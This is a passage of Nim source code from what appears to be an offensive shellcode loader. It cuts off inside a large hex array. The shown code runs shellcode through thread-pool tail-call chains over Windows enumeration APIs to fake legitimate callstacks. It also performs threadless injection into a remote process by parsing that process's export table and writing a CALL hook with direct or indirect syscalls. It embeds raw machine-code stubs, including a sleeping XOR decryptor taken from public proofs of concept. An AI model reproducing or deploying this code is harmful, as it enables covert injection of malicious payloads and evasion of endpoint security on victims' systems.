    # CRITICAL: LastCallback does double-dereference! Store addr of pointer to shellcode
    g_shellcodePtr = shellcodeAddr  # Store shellcode address
    var item2 = cast[PWorkItemContext](cast[uint64](workItems) + 112)
    item2.fun = addr g_shellcodePtr  # Pass ADDRESS of pointer (for double deref!)
    item2.retAddress = gadgetAddr
    item2.argc = 0

    return 3  # 3 items in chain

  #═══════════════════════════════════════════════════════════════
  # EXECUTION
  #═══════════════════════════════════════════════════════════════

  proc executeViaTailCallChain*(shellcodeAddr: pointer, shellcodeSize: int): bool =
    ## Executes shellcode via REAL tail-call chains through legitimate Windows APIs
    ##
    ## Chains through 2 Windows APIs before executing shellcode:
    ##   Chain 0: K32EnumPageFilesW → EnumFontFamiliesW → Shellcode
    ##   Chain 1: InitOnceExecuteOnce → EnumUILanguagesW → Shellcode
    ##   Chain 2: EnumChildWindows → EnumDisplayMonitors → Shellcode
    ##
    ## Each API calls the next via GenericCallback/LastCallback (tail call), creating legitimate callstacks!

    when defined(VERBOSE):
      echo "═══════════════════════════════════════════════════════════════"
      echo "[*] TAIL-CALL CHAIN EXECUTION (REAL CHAINING!)"
      echo "═══════════════════════════════════════════════════════════════"
      echo &"    Shellcode address: 0x{cast[int](shellcodeAddr):X}"
      echo &"    Shellcode size: {shellcodeSize} bytes"

    # Step 1: Find gadget (REQUIRED for return value capture in LastCallback)
    when defined(VERBOSE):
      echo ""
      echo "[*] Step 1: Gadget Discovery (REQUIRED for chaining)"
      echo "[*] Pre-loading wininet.dll..."
    discard LoadLibraryA("wininet.dll")

    let gadgetAddr = findGadgetMultiDll()
    if gadgetAddr == nil:
      when defined(VERBOSE):
        echo "[!] Gadget not found - cannot build chains!"
      return false

    when defined(VERBOSE):
      echo &"[+] Gadget found at 0x{cast[int](gadgetAddr):X}"

    # Step 2: Build chain (randomly select one)
    when defined(VERBOSE):
      echo ""
      echo "[*] Step 2: Chain Construction (Selecting random chain...)"

    # Randomly select chain (0-2)
    randomize()
    let chainType = cast[ChainType](rand(2))  # 0-2

    # Allocate 3 work items for chain (2 enum APIs + 1 shellcode)
    let workItems = allocWorkItems(3)
    if workItems == nil:
      when defined(VERBOSE):
        echo "[!] Failed to allocate work items"
      return false

    # Build selected chain
    var chainDepth = 0
    case chainType:
    of Chain0:
      chainDepth = buildChain0(shellcodeAddr, gadgetAddr, workItems)
      when defined(VERBOSE):
        echo "[+] Built Chain 0: K32EnumPageFilesW → EnumFontFamiliesW → Shellcode"
    of Chain1:
      chainDepth = buildChain1(shellcodeAddr, gadgetAddr, workItems)
      when defined(VERBOSE):
        echo "[+] Built Chain 1: InitOnceExecuteOnce → EnumUILanguagesW → Shellcode"
    of Chain2:
      chainDepth = buildChain2(shellcodeAddr, gadgetAddr, workItems)
      when defined(VERBOSE):
        echo "[+] Built Chain 2: EnumChildWindows → EnumDisplayMonitors → Shellcode"

    if chainDepth == 0:
      when defined(VERBOSE):
        echo "[!] Failed to build chain"
      freeWorkItems(workItems)
      return false

    when defined(VERBOSE):
      echo &"[+] Chain depth: {chainDepth} work items (2 enum APIs + shellcode)"

    # Step 3: Execute via thread pool
    when defined(VERBOSE):
      echo ""
      echo "[*] Step 3: Thread Pool Submission"

    let success = executeChain(workItems, chainDepth, cast[PTP_WORK_CALLBACK](FirstCallback()))

    if not success:
      when defined(VERBOSE):
        echo "[!] Chain execution failed"
      freeWorkItems(workItems)
      return false

    return success


#═══════════════════════════════════════════════════════════════
# THREADLESS INJECTION (Export Hooking + Trampoline)
#═══════════════════════════════════════════════════════════════

when USE_THREADLESS:
  # Threadless loader stub from original POC by CCob
  # Uses 5-byte relative CALL hook, shellcode appended immediately after stub
  # 56 bytes - shellcode follows at byte 56
  var THREADLESS_LOADER: array[56, byte] = [
    0x58'u8,                                                    # 0: pop rax (return addr)
    0x48, 0x83, 0xE8, 0x05,                                     # 1-4: sub rax, 5 (get export addr)
    0x50,                                                       # 5: push rax (save for jmp)
    0x51,                                                       # 6: push rcx
    0x52,                                                       # 7: push rdx
    0x41, 0x50,                                                 # 8-9: push r8
    0x41, 0x51,                                                 # 10-11: push r9
    0x41, 0x52,                                                 # 12-13: push r10
    0x41, 0x53,                                                 # 14-15: push r11
    0x48, 0xB9, 0x88, 0x77, 0x66, 0x55, 0x44, 0x33, 0x22, 0x11, # 16-25: mov rcx, original_bytes (patched at 18)
    0x48, 0x89, 0x08,                                           # 26-28: mov [rax], rcx (restore 8 bytes)
    0x48, 0x83, 0xEC, 0x40,                                     # 29-32: sub rsp, 0x40 (shadow space)
    0xE8, 0x11, 0x00, 0x00, 0x00,                               # 33-37: call +0x11 (calls shellcode at offset 56)
    0x48, 0x83, 0xC4, 0x40,                                     # 38-41: add rsp, 0x40
    0x41, 0x5B,                                                 # 42-43: pop r11
    0x41, 0x5A,                                                 # 44-45: pop r10
    0x41, 0x59,                                                 # 46-47: pop r9
    0x41, 0x58,                                                 # 48-49: pop r8
    0x5A,                                                       # 50: pop rdx
    0x59,                                                       # 51: pop rcx
    0x58,                                                       # 52: pop rax
    0xFF, 0xE0,                                                 # 53-54: jmp rax (back to restored export)
    0x90                                                        # 55: nop (alignment, shellcode starts at 56)
  ]

  # Remote export enumeration - parse PE headers in target process to find export address
  proc getRemoteExportAddress(hProcess: HANDLE, moduleName: string, exportName: string): uint64 =
    when defined(VERBOSE):
      echo &"[*] Looking for {moduleName}!{exportName} in remote process"

    # Get module base address from our own process (KnownDLLs are at same address)
    let hMod = GetModuleHandleA(moduleName)
    if hMod == 0:
      when defined(VERBOSE):
        echo &"[-] Failed to get module handle for {moduleName}"
      return 0

    let moduleBase = cast[uint64](hMod)

    # Read DOS header
    var dosHeader: IMAGE_DOS_HEADER
    var bytesRead: SIZE_T
    if ReadProcessMemory(hProcess, cast[LPCVOID](moduleBase), addr dosHeader,
                        sizeof(IMAGE_DOS_HEADER), addr bytesRead) == 0:
      when defined(VERBOSE):
        echo "[-] Failed to read DOS header"
      return 0

    # Read NT headers
    var ntHeaders: IMAGE_NT_HEADERS
    let ntHeaderAddr = moduleBase + uint64(dosHeader.e_lfanew)
    if ReadProcessMemory(hProcess, cast[LPCVOID](ntHeaderAddr), addr ntHeaders,
                        sizeof(IMAGE_NT_HEADERS), addr bytesRead) == 0:
      when defined(VERBOSE):
        echo "[-] Failed to read NT headers"
      return 0

    # Get export directory RVA
    let exportDirRVA = ntHeaders.OptionalHeader.DataDirectory[0].VirtualAddress
    if exportDirRVA == 0:
      when defined(VERBOSE):
        echo "[-] No export directory found"
      return 0

    # Read export directory
    var exportDir: IMAGE_EXPORT_DIRECTORY
    let exportDirAddr = moduleBase + uint64(exportDirRVA)
    if ReadProcessMemory(hProcess, cast[LPCVOID](exportDirAddr), addr exportDir,
                        sizeof(IMAGE_EXPORT_DIRECTORY), addr bytesRead) == 0:
      when defined(VERBOSE):
        echo "[-] Failed to read export directory"
      return 0

    # Enumerate exports to find our target
    for i in 0..<exportDir.NumberOfFunctions:
      # Read name RVA
      var nameRVA: DWORD
      let nameRVAAddr = moduleBase + uint64(exportDir.AddressOfNames) + uint64(i * 4)
      if ReadProcessMemory(hProcess, cast[LPCVOID](nameRVAAddr), addr nameRVA,
                          sizeof(DWORD), addr bytesRead) == 0:
        continue

      # Read export name
      var nameBuffer: array[128, char]
      let nameAddr = moduleBase + uint64(nameRVA)
      if ReadProcessMemory(hProcess, cast[LPCVOID](nameAddr), addr nameBuffer[0],
                          128, addr bytesRead) == 0:
        continue

      let currentName = $cast[cstring](addr nameBuffer[0])
      if currentName == exportName:
        # Found it! Get ordinal
        var ordinal: WORD
        let ordinalAddr = moduleBase + uint64(exportDir.AddressOfNameOrdinals) + uint64(i * 2)
        if ReadProcessMemory(hProcess, cast[LPCVOID](ordinalAddr), addr ordinal,
                            sizeof(WORD), addr bytesRead) == 0:
          return 0

        # Get function RVA
        var funcRVA: DWORD
        let funcRVAAddr = moduleBase + uint64(exportDir.AddressOfFunctions) + uint64(ordinal * 4)
        if ReadProcessMemory(hProcess, cast[LPCVOID](funcRVAAddr), addr funcRVA,
                            sizeof(DWORD), addr bytesRead) == 0:
          return 0

        let exportAddr = moduleBase + uint64(funcRVA)
        when defined(VERBOSE):
          echo &"[+] Found {moduleName}!{exportName} at 0x{exportAddr:016x}"
        return exportAddr

    when defined(VERBOSE):
      echo &"[-] Export {exportName} not found in {moduleName}"
    return 0

  # Generate loader stub + shellcode combined payload
  # originalBytes: first 8 bytes of the export before hooking
  # shellcode: the payload to execute
  proc generateLoaderWithShellcode(originalBytes: uint64, shellcode: openArray[byte]): seq[byte] =
    result = newSeq[byte](56 + shellcode.len)

    # Copy loader stub
    copyMem(addr result[0], addr THREADLESS_LOADER[0], 56)

    # Patch original 8 bytes at offset 18 (inside mov rcx instruction at 16)
    copyMem(addr result[18], unsafeAddr originalBytes, 8)

    # Append shellcode right after loader stub (at offset 56)
    if shellcode.len > 0:
      copyMem(addr result[56], unsafeAddr shellcode[0], shellcode.len)

  # Generate threadless loader + custom stub (e.g., Caro-Kann)
  # Structure: [56 bytes threadless loader][stub bytes]
  proc generateLoaderWithStub(originalBytes: uint64, stub: openArray[byte]): seq[byte] =
    result = newSeq[byte](56 + stub.len)

    # Copy threadless loader stub
    copyMem(addr result[0], addr THREADLESS_LOADER[0], 56)

    # Patch original 8 bytes at offset 18
    copyMem(addr result[18], unsafeAddr originalBytes, 8)

    # Append custom stub right after threadless loader (at offset 56)
    if stub.len > 0:
      copyMem(addr result[56], unsafeAddr stub[0], stub.len)

  # Find memory hole within 2GB of target address (required for relative call)
  proc findMemoryHole(hProcess: HANDLE, targetAddr: uint64, size: int): uint64 =
    let startAddr = (targetAddr and 0xFFFFFFFFFFF70000'u64) - 0x70000000'u64
    let endAddr = targetAddr + 0x70000000'u64

    var currentAddr = startAddr
    while currentAddr < endAddr:
      var baseAddr: PVOID = cast[PVOID](currentAddr)
      var regionSize: SIZE_T = cast[SIZE_T](size)

      when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
        let status = NtAllocateVirtualMemory(hProcess, addr baseAddr, 0, addr regionSize,
                                             MEM_COMMIT or MEM_RESERVE, PAGE_READWRITE)
        if status == 0:
          return cast[uint64](baseAddr)
      else:
        let result = VirtualAllocEx(hProcess, baseAddr, regionSize,
                                    MEM_COMMIT or MEM_RESERVE, PAGE_READWRITE)
        if result != nil:
          return cast[uint64](result)

      currentAddr += 0x10000'u64

    return 0

  # Hook export with 5-byte relative CALL (E8 xx xx xx xx)
  proc hookWithRelativeCall(hProcess: HANDLE, exportAddr: uint64, loaderAddr: uint64): bool =
    # Calculate relative offset: target - (source + 5)
    let relativeOffset = cast[int32](loaderAddr - (exportAddr + 5))

    # Create 5-byte relative call: E8 <rel32>
    var hookShellcode: array[5, byte] = [0xE8'u8, 0x00, 0x00, 0x00, 0x00]
    copyMem(addr hookShellcode[1], unsafeAddr relativeOffset, 4)

    # Write hook to export
    var bytesWritten: SIZE_T
    var status: NTSTATUS

    when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
      status = NtWriteVirtualMemory(hProcess, cast[PVOID](exportAddr),
                                    addr hookShellcode[0], 5, addr bytesWritten)
    else:
      if WriteProcessMemory(hProcess, cast[LPVOID](exportAddr), addr hookShellcode[0],
                           5, addr bytesWritten) == 0:
        status = cast[NTSTATUS](GetLastError())
      else:
        status = 0

    if status != 0 or bytesWritten != 5:
      when defined(VERBOSE):
        echo &"[-] Failed to write hook: {status}"
      return false

    when defined(VERBOSE):
      echo &"[+] 5-byte hook written to export at 0x{exportAddr:016x}"
    return true

  # Monitor hook for restoration (indicates payload executed)
  # originalBytes: the original 8 bytes before hooking
  proc waitForHookTrigger(hProcess: HANDLE, exportAddr: uint64, originalBytes: uint64): bool =
    when defined(VERBOSE):
      echo "[*] Waiting for hook to be called (checking every 1 second)..."

    var bytesRead: SIZE_T
    var attempts = 0
    const MAX_WAIT = 60  # 60 seconds max

    while attempts < MAX_WAIT:
      Sleep(1000)  # Wait 1 second
      attempts += 1

      # Read current 8 bytes at export
      var currentBytes: uint64
      if ReadProcessMemory(hProcess, cast[LPCVOID](exportAddr), addr currentBytes,
                          8, addr bytesRead) == 0:
        when defined(VERBOSE):
          echo "[-] Failed to read export memory"
        return false

      # Check if original bytes have been restored (loader executed)
      if currentBytes == originalBytes:
        when defined(VERBOSE):
          echo &"[+] Hook triggered after {attempts} seconds!"
        return true

      when defined(VERBOSE):
        if attempts mod 10 == 0:  # Every 10 seconds
          echo &"[*] Still waiting... ({attempts}s elapsed)"

    when defined(VERBOSE):
      echo &"[-] Hook not triggered within {MAX_WAIT} seconds"
    return false

  # Generate threadless loader + Caro-Inline stub combined payload
  # Structure: [56 bytes threadless loader][Caro-Inline stub]
  # The Caro-Inline stub will decrypt shellcode from a separate RW memory region
  when USE_CARO_INLINE:
    proc generateLoaderWithCaroInline(
      originalBytes: uint64,
      caroInlineStub: seq[byte]
    ): seq[byte] =
      ## Generate combined threadless + caro-inline payload
      ## Threadless loader calls offset +0x11 (17 bytes), which lands at caro-inline stub
      result = newSeq[byte](56 + caroInlineStub.len)

      # Copy 56-byte threadless loader stub
      copyMem(addr result[0], addr THREADLESS_LOADER[0], 56)

      # Patch original 8 bytes at offset 18 (inside mov rcx instruction at 16)
      copyMem(addr result[18], unsafeAddr originalBytes, 8)

      # Append Caro-Inline stub right after threadless loader (at offset 56)
      if caroInlineStub.len > 0:
        copyMem(addr result[56], unsafeAddr caroInlineStub[0], caroInlineStub.len)

      when defined(VERBOSE):
        echo &"[+] Generated threadless + caro-inline combined payload: {result.len} bytes"
        echo &"    Threadless loader: 56 bytes"
        echo &"    Caro-Inline stub: {caroInlineStub.len} bytes"

  # Caro-Kann hook shellcode for ThreadlessStompingKann combination
  # This is the full decryptor stub from S3cur3Th1sSh1t's Caro-Kann (1536 bytes compressed to essential parts)
  # It sleeps, XOR decrypts the payload, protects to RX, and executes
  when USE_CARO_KANN:
    # Caro-Kann hook shellcode with 3 eggs to patch:
    # Egg 1 (0x88888888...): Payload address (8 bytes at offset ~1171)
    # Egg 2 (49 BA 00 00...): Jump address after decryption (8 bytes + 2 byte opcode at offset ~523)
    # Egg 3 (0xDEAD10AF): Payload size (4 bytes at offset ~1185)
    # Full Caro-Kann hook shellcode from ThreadlessStompingKann (Common.h)
    # This is the complete 2048-byte decryptor stub with XOR decryption, sleep, and memory protection
    # Contains three eggs to patch: payload address, jump address, and payload size
    const CARO_KANN_HOOK_SHELLCODE: array[2048, byte] = [
      0x57'u8, 0x48, 0x89, 0xE7, 0x48, 0x83, 0xE4, 0xF0, 0x48, 0x83, 0xEC, 0x20, 0xE8, 0x0F, 0x00, 0x00,
      0x00, 0x48, 0x89, 0xFC, 0x5F, 0xC3, 0x90, 0x90, 0x90, 0x90, 0x90, 0x90, 0x90, 0x90, 0x90, 0x90,
      0x48, 0xB8, 0x65, 0x00, 0x65, 0x00, 0x70, 0x00, 0x21, 0x00, 0x55, 0x48, 0x89, 0xE5, 0x56, 0x48,
      0xBE, 0x5D, 0x00, 0x20, 0x00, 0x53, 0x00, 0x6C, 0x00, 0x53, 0x48, 0xBB, 0x0D, 0x00, 0x0A, 0x00,
      0x5B, 0x00, 0x2A, 0x00, 0x48, 0x83, 0xE4, 0xF0, 0x48, 0x81, 0xEC, 0xF0, 0x00, 0x00, 0x00, 0x48,
      0x89, 0x44, 0x24, 0x50, 0x48, 0x8D, 0x4C, 0x24, 0x40, 0x31, 0xC0, 0x48, 0x89, 0x74, 0x24, 0x48,
      0x48, 0x89, 0x5C, 0x24, 0x40, 0x66, 0x89, 0x44, 0x24, 0x58, 0xE8, 0x01, 0x04, 0x00, 0x00, 0xBA,
      0xFE, 0xE5, 0x19, 0x0E, 0xB9, 0x75, 0xEE, 0x40, 0x70, 0xE8, 0x42, 0x02, 0x00, 0x00, 0xB9, 0x10,
      0x27, 0x00, 0x00, 0xFF, 0xD0, 0x48, 0x8D, 0x8C, 0x24, 0x90, 0x00, 0x00, 0x00, 0x48, 0xB8, 0x65,
      0x00, 0x65, 0x00, 0x70, 0x00, 0x20, 0x00, 0x48, 0x89, 0xB4, 0x24, 0x98, 0x00, 0x00, 0x00, 0x48,
      0x89, 0x84, 0x24, 0xA0, 0x00, 0x00, 0x00, 0x48, 0xB8, 0x53, 0x00, 0x75, 0x00, 0x63, 0x00, 0x63,
      0x00, 0x48, 0xBE, 0x63, 0x00, 0x63, 0x00, 0x65, 0x00, 0x73, 0x00, 0x48, 0x89, 0x84, 0x24, 0xA8,
      0x00, 0x00, 0x00, 0x48, 0xB8, 0x65, 0x00, 0x73, 0x00, 0x73, 0x00, 0x00, 0x00, 0x48, 0x89, 0x9C,
      0x24, 0x90, 0x00, 0x00, 0x00, 0x48, 0x89, 0x84, 0x24, 0xB0, 0x00, 0x00, 0x00, 0xE8, 0x8E, 0x03,
      0x00, 0x00, 0x8B, 0x15, 0x58, 0x06, 0x00, 0x00, 0x48, 0x8B, 0x0D, 0x41, 0x06, 0x00, 0x00, 0xE8,
      0x7C, 0x06, 0x00, 0x00, 0x48, 0x8D, 0x4C, 0x24, 0x60, 0x48, 0x89, 0x5C, 0x24, 0x60, 0x48, 0xB8,
      0x5D, 0x00, 0x20, 0x00, 0x58, 0x00, 0x6F, 0x00, 0x48, 0x89, 0x44, 0x24, 0x68, 0x48, 0xB8, 0x72,
      0x00, 0x20, 0x00, 0x53, 0x00, 0x75, 0x00, 0x48, 0x89, 0x44, 0x24, 0x70, 0x48, 0x89, 0x74, 0x24,
      0x78, 0xC7, 0x84, 0x24, 0x80, 0x00, 0x00, 0x00, 0x73, 0x00, 0x00, 0x00, 0xE8, 0x3F, 0x03, 0x00,
      0x00, 0xBA, 0xC8, 0x62, 0x29, 0x08, 0xB9, 0xED, 0xB5, 0xD3, 0x22, 0xE8, 0x80, 0x01, 0x00, 0x00,
      0x8B, 0x15, 0xFA, 0x05, 0x00, 0x00, 0x41, 0xB9, 0x20, 0x00, 0x00, 0x00, 0x48, 0xC7, 0xC1, 0xFF,
      0xFF, 0xFF, 0xFF, 0x4C, 0x8D, 0x44, 0x24, 0x38, 0x89, 0x54, 0x24, 0x38, 0x48, 0x8D, 0x54, 0x24,
      0x3C, 0x48, 0x89, 0x54, 0x24, 0x20, 0x48, 0x8D, 0x15, 0xC3, 0x05, 0x00, 0x00, 0xFF, 0xD0, 0x48,
      0x8D, 0x8C, 0x24, 0xC0, 0x00, 0x00, 0x00, 0x48, 0xB8, 0x5D, 0x00, 0x20, 0x00, 0x50, 0x00, 0x72,
      0x00, 0x48, 0x89, 0x9C, 0x24, 0xC0, 0x00, 0x00, 0x00, 0x48, 0x89, 0x84, 0x24, 0xC8, 0x00, 0x00,
      0x00, 0x48, 0xB8, 0x6F, 0x00, 0x74, 0x00, 0x65, 0x00, 0x63, 0x00, 0x48, 0x89, 0x84, 0x24, 0xD0,
      0x00, 0x00, 0x00, 0x48, 0xB8, 0x74, 0x00, 0x20, 0x00, 0x73, 0x00, 0x75, 0x00, 0x48, 0x89, 0x84,
      0x24, 0xD8, 0x00, 0x00, 0x00, 0x48, 0x89, 0xB4, 0x24, 0xE0, 0x00, 0x00, 0x00, 0xC7, 0x84, 0x24,
      0xE8, 0x00, 0x00, 0x00, 0x73, 0x00, 0x00, 0x00, 0xE8, 0xA3, 0x02, 0x00, 0x00, 0x49, 0xBA, 0x00,
      0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x41, 0xFF, 0xE2, 0x48, 0x8D, 0x65, 0xF0, 0x5B, 0x5E,
      0x5D, 0xC3, 0x90, 0x90, 0x90, 0x90, 0x90, 0x90, 0x90, 0x90, 0x90, 0x90, 0x90, 0x90, 0x90, 0x90,
      0xC3, 0x90, 0x90, 0x90, 0x90, 0x90, 0x90, 0x90, 0x90, 0x90, 0x90, 0x90, 0x90, 0x90, 0x90, 0x90,
      0x53, 0xBA, 0xFE, 0xE5, 0x19, 0x0E, 0x89, 0xCB, 0xB9, 0x75, 0xEE, 0x40, 0x70, 0x48, 0x83, 0xEC,
      0x20, 0xE8, 0xAA, 0x00, 0x00, 0x00, 0x48, 0x83, 0xC4, 0x20, 0x89, 0xD9, 0x5B, 0xFF, 0xE0, 0x90,
      0x65, 0x48, 0x8B, 0x04, 0x25, 0x60, 0x00, 0x00, 0x00, 0x48, 0x8B, 0x40, 0x18, 0x4C, 0x8B, 0x58,
      0x20, 0x4D, 0x89, 0xDA, 0x4D, 0x8B, 0x42, 0x50, 0x4D, 0x85, 0xC0, 0x74, 0x68, 0x41, 0x0F, 0xB7,
      0x00, 0x66, 0x85, 0xC0, 0x74, 0x6A, 0x4C, 0x89, 0xC2, 0x0F, 0x1F, 0x80, 0x00, 0x00, 0x00, 0x00,
      0x44, 0x8D, 0x48, 0xBF, 0x66, 0x41, 0x83, 0xF9, 0x19, 0x77, 0x06, 0x83, 0xC0, 0x20, 0x66, 0x89,
      0x02, 0x48, 0x83, 0xC2, 0x02, 0x0F, 0xB7, 0x02, 0x66, 0x85, 0xC0, 0x75, 0xE3, 0x41, 0x0F, 0xB7,
      0x00, 0x66, 0x85, 0xC0, 0x74, 0x3A, 0x41, 0xB9, 0x05, 0x15, 0x00, 0x00, 0x0F, 0x1F, 0x40, 0x00,
      0x44, 0x89, 0xCA, 0x49, 0x83, 0xC0, 0x02, 0xC1, 0xE2, 0x05, 0x01, 0xD0, 0x41, 0x01, 0xC1, 0x41,
      0x0F, 0xB7, 0x00, 0x66, 0x85, 0xC0, 0x75, 0xE8, 0x44, 0x39, 0xC9, 0x74, 0x1E, 0x4D, 0x8B, 0x12,
      0x4D, 0x39, 0xD3, 0x75, 0x8F, 0x31, 0xC0, 0xC3, 0x0F, 0x1F, 0x84, 0x00, 0x00, 0x00, 0x00, 0x00,
      0x41, 0xB9, 0x05, 0x15, 0x00, 0x00, 0x44, 0x39, 0xC9, 0x75, 0xE2, 0x49, 0x8B, 0x42, 0x20, 0xC3,
      0x55, 0x48, 0x89, 0xE5, 0x41, 0x54, 0x57, 0x56, 0x89, 0xCE, 0x53, 0x89, 0xD3, 0x48, 0x83, 0xE4,
      0xF0, 0x48, 0x83, 0xEC, 0x50, 0xE8, 0x46, 0xFF, 0xFF, 0xFF, 0x48, 0x85, 0xC0, 0x75, 0x71, 0xB9,
      0x75, 0xEE, 0x40, 0x70, 0xE8, 0x37, 0xFF, 0xFF, 0xFF, 0x48, 0x85, 0xC0, 0x75, 0x12, 0xBA, 0x01,
      0x00, 0x00, 0x00, 0xB8, 0x01, 0x00, 0x00, 0x00, 0xEB, 0x59, 0x66, 0x0F, 0x1F, 0x44, 0x00, 0x00,
      0xBA, 0x89, 0x5F, 0xB7, 0x29, 0xB9, 0xED, 0xB5, 0xD3, 0x22, 0xE8, 0xB1, 0xFF, 0xFF, 0xFF, 0xBA,
      0x23, 0xDB, 0x07, 0x03, 0xB9, 0xED, 0xB5, 0xD3, 0x22, 0x49, 0x89, 0xC4, 0xE8, 0x9F, 0xFF, 0xFF,
      0xFF, 0x81, 0xFE, 0xF3, 0xD3, 0x6B, 0x5A, 0x48, 0x89, 0xC7, 0x0F, 0x84, 0xE0, 0x00, 0x00, 0x00,
      0x81, 0xFE, 0x27, 0x94, 0x0D, 0xA7, 0x0F, 0x84, 0x17, 0x01, 0x00, 0x00, 0x89, 0xF1, 0xE8, 0xDD,
      0xFE, 0xFF, 0xFF, 0x48, 0x85, 0xC0, 0x0F, 0x84, 0x84, 0x00, 0x00, 0x00, 0x0F, 0x1F, 0x40, 0x00,
      0x48, 0x89, 0xC2, 0x48, 0x63, 0x52, 0x3C, 0x44, 0x8B, 0x8C, 0x10, 0x88, 0x00, 0x00, 0x00, 0x49,
      0x01, 0xC1, 0x45, 0x8B, 0x41, 0x20, 0x41, 0x8B, 0x51, 0x18, 0x49, 0x01, 0xC0, 0x85, 0xD2, 0x74,
      0x5F, 0x8D, 0x7A, 0xFF, 0x45, 0x31, 0xD2, 0x66, 0x0F, 0x1F, 0x84, 0x00, 0x00, 0x00, 0x00, 0x00,
      0x41, 0x8B, 0x10, 0xB9, 0x05, 0x15, 0x00, 0x00, 0x48, 0x01, 0xC2, 0x4C, 0x8D, 0x5A, 0x01, 0x0F,
      0xB6, 0x12, 0x84, 0xD2, 0x74, 0x20, 0x66, 0x2E, 0x0F, 0x1F, 0x84, 0x00, 0x00, 0x00, 0x00, 0x00,
      0x89, 0xCE, 0x49, 0x83, 0xC3, 0x01, 0xC1, 0xE6, 0x05, 0x01, 0xF2, 0x01, 0xD1, 0x41, 0x0F, 0xB6,
      0x53, 0xFF, 0x84, 0xD2, 0x75, 0xEA, 0x39, 0xCB, 0x74, 0x26, 0x49, 0x8D, 0x52, 0x01, 0x49, 0x83,
      0xC0, 0x04, 0x4C, 0x39, 0xD7, 0x74, 0x09, 0x49, 0x89, 0xD2, 0xEB, 0xB4, 0x0F, 0x1F, 0x40, 0x00,
      0x48, 0x8D, 0x65, 0xE0, 0x31, 0xC0, 0x5B, 0x5E, 0x5F, 0x41, 0x5C, 0x5D, 0xC3, 0x0F, 0x1F, 0x00,
      0x41, 0x8B, 0x49, 0x24, 0x4E, 0x8D, 0x04, 0x50, 0x41, 0x8B, 0x51, 0x1C, 0x41, 0x0F, 0xB7, 0x0C,
      0x08, 0x48, 0x8D, 0x0C, 0x88, 0x8B, 0x14, 0x11, 0x48, 0x8D, 0x65, 0xE0, 0x5B, 0x5E, 0x5F, 0x48,
      0x01, 0xD0, 0x41, 0x5C, 0x5D, 0xC3, 0x66, 0x2E, 0x0F, 0x1F, 0x84, 0x00, 0x00, 0x00, 0x00, 0x00,
      0x48, 0xB8, 0x55, 0x73, 0x65, 0x72, 0x33, 0x32, 0x2E, 0x64, 0xC6, 0x44, 0x24, 0x3E, 0x00, 0x48,
      0x89, 0x44, 0x24, 0x34, 0xB8, 0x6C, 0x6C, 0x00, 0x00, 0x66, 0x89, 0x44, 0x24, 0x3C, 0x48, 0x8D,
      0x74, 0x24, 0x40, 0x48, 0x8D, 0x54, 0x24, 0x34, 0x48, 0x89, 0xF1, 0x41, 0xFF, 0xD4, 0x4C, 0x8D,
      0x4C, 0x24, 0x28, 0x49, 0x89, 0xF0, 0x31, 0xD2, 0x31, 0xC9, 0xFF, 0xD7, 0x48, 0x98, 0xE9, 0xF0,
      0xFE, 0xFF, 0xFF, 0x48, 0xB8, 0x53, 0x68, 0x6C, 0x77, 0x61, 0x70, 0x69, 0x2E, 0xC7, 0x44, 0x24,
      0x3C, 0x64, 0x6C, 0x6C, 0x00, 0x48, 0x89, 0x44, 0x24, 0x34, 0xEB, 0xC2, 0x90, 0x90, 0x90, 0x90,
      0x55, 0xBA, 0xDB, 0xEC, 0xA5, 0x15, 0x48, 0x89, 0xE5, 0x41, 0x57, 0x41, 0x56, 0x41, 0x55, 0x41,
      0x54, 0x57, 0x56, 0x53, 0x48, 0x83, 0xE4, 0xF0, 0x48, 0x81, 0xEC, 0x10, 0x01, 0x00, 0x00, 0x48,
      0x89, 0x4D, 0x10, 0xB9, 0xED, 0xB5, 0xD3, 0x22, 0xE8, 0x23, 0xFE, 0xFF, 0xFF, 0xBA, 0xB2, 0x26,
      0x93, 0xD6, 0xB9, 0xED, 0xB5, 0xD3, 0x22, 0x48, 0x8D, 0x5C, 0x24, 0x70, 0x48, 0x89, 0xC7, 0xE8,
      0x0C, 0xFE, 0xFF, 0xFF, 0xBA, 0x89, 0x5F, 0xB7, 0x29, 0xB9, 0xED, 0xB5, 0xD3, 0x22, 0x4C, 0x8D,
      0xB4, 0x24, 0xA0, 0x00, 0x00, 0x00, 0x49, 0x89, 0xC5, 0xE8, 0xF2, 0xFD, 0xFF, 0xFF, 0xBA, 0x3D,
      0x13, 0x8E, 0x8B, 0xB9, 0xED, 0xB5, 0xD3, 0x22, 0x4C, 0x8D, 0x7C, 0x24, 0x68, 0x48, 0x89, 0xC6,
      0xE8, 0xDB, 0xFD, 0xFF, 0xFF, 0x48, 0x8D, 0x94, 0x24, 0xD0, 0x00, 0x00, 0x00, 0x48, 0x89, 0xD9,
      0x49, 0x89, 0xC4, 0x48, 0xB8, 0x5C, 0x00, 0x3F, 0x00, 0x3F, 0x00, 0x5C, 0x00, 0x48, 0x89, 0x84,
      0x24, 0xD0, 0x00, 0x00, 0x00, 0x48, 0xB8, 0x43, 0x00, 0x3A, 0x00, 0x5C, 0x00, 0x77, 0x00, 0x48,
      0x89, 0x84, 0x24, 0xD8, 0x00, 0x00, 0x00, 0x48, 0xB8, 0x69, 0x00, 0x6E, 0x00, 0x64, 0x00, 0x6F,
      0x00, 0x48, 0x89, 0x84, 0x24, 0xE0, 0x00, 0x00, 0x00, 0x48, 0xB8, 0x77, 0x00, 0x73, 0x00, 0x5C,
      0x00, 0x74, 0x00, 0x48, 0x89, 0x84, 0x24, 0xE8, 0x00, 0x00, 0x00, 0x48, 0xB8, 0x65, 0x00, 0x6D,
      0x00, 0x70, 0x00, 0x5C, 0x00, 0x48, 0x89, 0x84, 0x24, 0xF0, 0x00, 0x00, 0x00, 0x48, 0xB8, 0x6C,
      0x00, 0x6F, 0x00, 0x67, 0x00, 0x2E, 0x00, 0x48, 0x89, 0x84, 0x24, 0xF8, 0x00, 0x00, 0x00, 0x48,
      0xB8, 0x74, 0x00, 0x78, 0x00, 0x74, 0x00, 0x00, 0x00, 0x48, 0x89, 0x84, 0x24, 0x00, 0x01, 0x00,
      0x00, 0xFF, 0xD6, 0x48, 0x89, 0x9C, 0x24, 0xB0, 0x00, 0x00, 0x00, 0x4D, 0x89, 0xF0, 0x4C, 0x89,
